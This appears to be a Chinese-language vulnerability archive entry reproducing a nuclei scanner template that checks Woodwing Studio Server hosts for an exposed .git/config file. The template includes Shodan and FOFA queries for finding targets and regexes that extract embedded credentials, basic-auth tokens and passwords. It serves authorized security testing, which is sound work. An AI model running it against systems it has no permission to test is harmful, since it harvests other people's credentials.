---
title: 'woodwing-git: Woodwing Studio Server - Git Config'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Woodwing Studio Server
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/woodwing-git.yaml
biupoc_url: https://poc.biu.life/ti/i_bg_YrQ68rN4izeloXEx7Sz1k-j3liRu8VyXIA2haXl11cVq2qoME0Z0QBAa1y6EQakJYzWliwLjVv0gfE7bav4yw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/woodwing-git.yaml
- https://helpcenter.woodwing.com/hc/en-us/articles/360041822511-Configuring-Studio-Server
- https://helpcenter.woodwing.com/hc/en-us/articles/360041822471-Location-of-the-Studio-Server-configuration-files
- https://github.com/WoodWing/configJson-Studio-Server-Plugin
- https://woodwing.github.io/enterprise-integration-guide/
---

# woodwing-git: Woodwing Studio Server - Git Config

> 数据来源：[BiuPoC](https://poc.biu.life/ti/i_bg_YrQ68rN4izeloXEx7Sz1k-j3liRu8VyXIA2haXl11cVq2qoME0Z0QBAa1y6EQakJYzWliwLjVv0gfE7bav4yw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Woodwing Studio Server
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Woodwing Studio Server .git/config file exposed.

## PoC

```yaml
id: woodwing-git

info:
  name: Woodwing Studio Server - Git Config
  author: pdteam
  severity: medium
  description: Woodwing Studio Server .git/config file exposed.
  reference:
    - https://twitter.com/ynsmroztas/status/1680961398011047936
  metadata:
    max-request: 2
    shodan-query: http.title:"WoodWing Studio Server"
    fofa-query: title=="WoodWing Studio Server"
  tags: misconfig,woodwing,git,config,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/Server/.git/config"
      - "{{BaseURL}}/StudioServer/.git/config"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - "!contains_all(tolower(body), '<html', '<body')"
          - "contains_all(tolower(body), '[credentials]', '[core]')"
          - "status_code == 200"
        condition: and

    extractors:
      - type: regex
        group: 1
        regex:
          - "url ?= ?https?://(.*:.*)@"
          - "AUTHORIZATION: basic (.*)"
          - "pass = (.*)"
# digest: 4a0a00473045022100b2cab17a543711543d37536053c9e9172b7c50b334a1d676ab07e041f67db3c902207853dcdfdc6c648c52e8cfc9da97bf5de169d84df91def58cf16dd4b3320d7a0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_woodwing-git-woodwing-studio-server-git-config.yaml`](../../pocs/2025/2025_woodwing-git-woodwing-studio-server-git-config.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/woodwing-git.yaml
- https://helpcenter.woodwing.com/hc/en-us/articles/360041822511-Configuring-Studio-Server
- https://helpcenter.woodwing.com/hc/en-us/articles/360041822471-Location-of-the-Studio-Server-configuration-files
- https://github.com/WoodWing/configJson-Studio-Server-Plugin
- https://woodwing.github.io/enterprise-integration-guide/
